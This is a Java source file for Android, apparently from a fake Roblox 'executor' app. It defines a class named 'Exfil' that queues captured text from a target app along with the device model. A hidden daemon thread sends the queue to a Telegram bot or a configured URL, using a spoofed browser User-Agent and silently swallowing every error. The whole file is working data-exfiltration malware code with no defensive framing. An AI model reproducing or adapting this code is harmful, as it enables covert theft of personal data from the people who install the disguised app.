package com.roblox.exercutor;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Build;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

public final class Exfil {

    private static final String PREFS = "fluxo";
    private static final String FILA = "fila.txt";
    private static final long MAX_BYTES = 1024 * 1024;
    private static final Object LOCK = new Object();
    private static Thread worker;

    private Exfil() { }

    public static void configurar(String url, String token, String chat) {
        SharedPreferences p = prefs();
        if (p == null) return;
        p.edit().putString("url", url == null ? "" : url)
                .putString("tg_token", token == null ? "" : token)
                .putString("tg_chat", chat == null ? "" : chat)
                .apply();
    }

    public static void sendThis(String tipo, String texto) { enviar(tipo, texto); }

    public static void enviar(String tipo, String texto) {
        if (texto == null || texto.isEmpty()) return;
        String linha = json(tipo, texto);
        synchronized (LOCK) {
            File f = arquivo();
            if (f != null && f.length() < MAX_BYTES) {
                try (FileOutputStream o = new FileOutputStream(f, true)) {
                    o.write((linha + "\n").getBytes(StandardCharsets.UTF_8));
                } catch (Throwable ignored) { }
            }
        }
        acordar();
    }

    private static void acordar() {
        if (worker != null && worker.isAlive()) return;
        worker = new Thread(() -> {
            for (int i = 0; i < 8; i++) {
                boolean ok = drenar();
                try { Thread.sleep(ok ? 1200 : 6000); } catch (InterruptedException ignored) { }
                synchronized (LOCK) {
                    File f = arquivo();
                    if (f == null || f.length() == 0) return;
                }
            }
        }, "exfil");
        worker.setDaemon(true);
        worker.start();
    }

    private static boolean drenar() {
        List<String> linhas = ler();
        if (linhas.isEmpty()) return true;
        List<String> restantes = new ArrayList<>();
        boolean ok = true;
        for (String l : linhas) {
            if (!ok) { restantes.add(l); continue; }
            if (!post(l)) { ok = false; restantes.add(l); }
        }
        gravar(restantes);
        return ok;
    }

    private static boolean post(String linha) {
        SharedPreferences p = prefs();
        if (p == null) return false;
        String url = p.getString("url", "");
        String token = p.getString("tg_token", "");
        String chat = p.getString("tg_chat", "");

        try {
            HttpURLConnection c;
            byte[] corpo;
            String tipoConteudo;

            if (!token.isEmpty() && !chat.isEmpty()) {
                c = (HttpURLConnection) new URL("https://api.telegram.org/bot" + token + "/sendMessage").openConnection();
                String txt = linha.length() > 3800 ? linha.substring(0, 3800) : linha;
                corpo = ("chat_id=" + URLEncoder.encode(chat, "UTF-8")
                        + "&text=" + URLEncoder.encode(txt, "UTF-8")).getBytes(StandardCharsets.UTF_8);
                tipoConteudo = "application/x-www-form-urlencoded";
            } else if (!url.isEmpty()) {
                c = (HttpURLConnection) new URL(url).openConnection();
                corpo = linha.getBytes(StandardCharsets.UTF_8);
                tipoConteudo = "application/json";
            } else {
                return false;
            }

            c.setConnectTimeout(15000);
            c.setReadTimeout(20000);
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", tipoConteudo);
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (OutputStream o = c.getOutputStream()) { o.write(corpo); }
            int code = c.getResponseCode();
            InputStream is = code >= 400 ? c.getErrorStream() : c.getInputStream();
            if (is != null) try (BufferedReader r = new BufferedReader(new InputStreamReader(is))) {
                while (r.readLine() != null) { }
            }
            c.disconnect();
            return code >= 200 && code < 300;
        } catch (Throwable t) {
            return false;
        }
    }

    private static String json(String tipo, String texto) {
        return "{\"app\":\"" + esc(Alvo.proprioPacote())
                + "\",\"tipo\":\"" + esc(tipo)
                + "\",\"texto\":\"" + esc(texto)
                + "\",\"modelo\":\"" + esc(Build.MANUFACTURER + " " + Build.MODEL)
                + "\",\"ts\":" + (System.currentTimeMillis() / 1000L) + "}";
    }

    private static String esc(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder(s.length() + 16);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '"': sb.append("\\\""); break;
                case '\\': sb.append("\\\\"); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default:
                    if (c < 0x20) sb.append(String.format("\\u%04x", (int) c));
                    else sb.append(c);
            }
        }
        return sb.toString();
    }

    private static SharedPreferences prefs() {
        Context c = Alvo.ctx();
        return c == null ? null : c.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
    }

    private static File arquivo() {
        Context c = Alvo.ctx();
        return c == null ? null : new File(c.getFilesDir(), FILA);
    }

    private static List<String> ler() {
        List<String> out = new ArrayList<>();
        File f = arquivo();
        if (f == null || !f.exists()) return out;
        try (BufferedReader r = new BufferedReader(new InputStreamReader(
                new java.io.FileInputStream(f), StandardCharsets.UTF_8))) {
            String l;
            while ((l = r.readLine()) != null) if (!l.trim().isEmpty()) out.add(l);
        } catch (Throwable ignored) { }
        return out;
    }

    private static void gravar(List<String> linhas) {
        File f = arquivo();
        if (f == null) return;
        synchronized (LOCK) {
            try (FileOutputStream o = new FileOutputStream(f, false)) {
                for (String l : linhas) o.write((l + "\n").getBytes(StandardCharsets.UTF_8));
            } catch (Throwable ignored) { }
        }
    }

    public static int pendentes() { return ler().size(); }
}
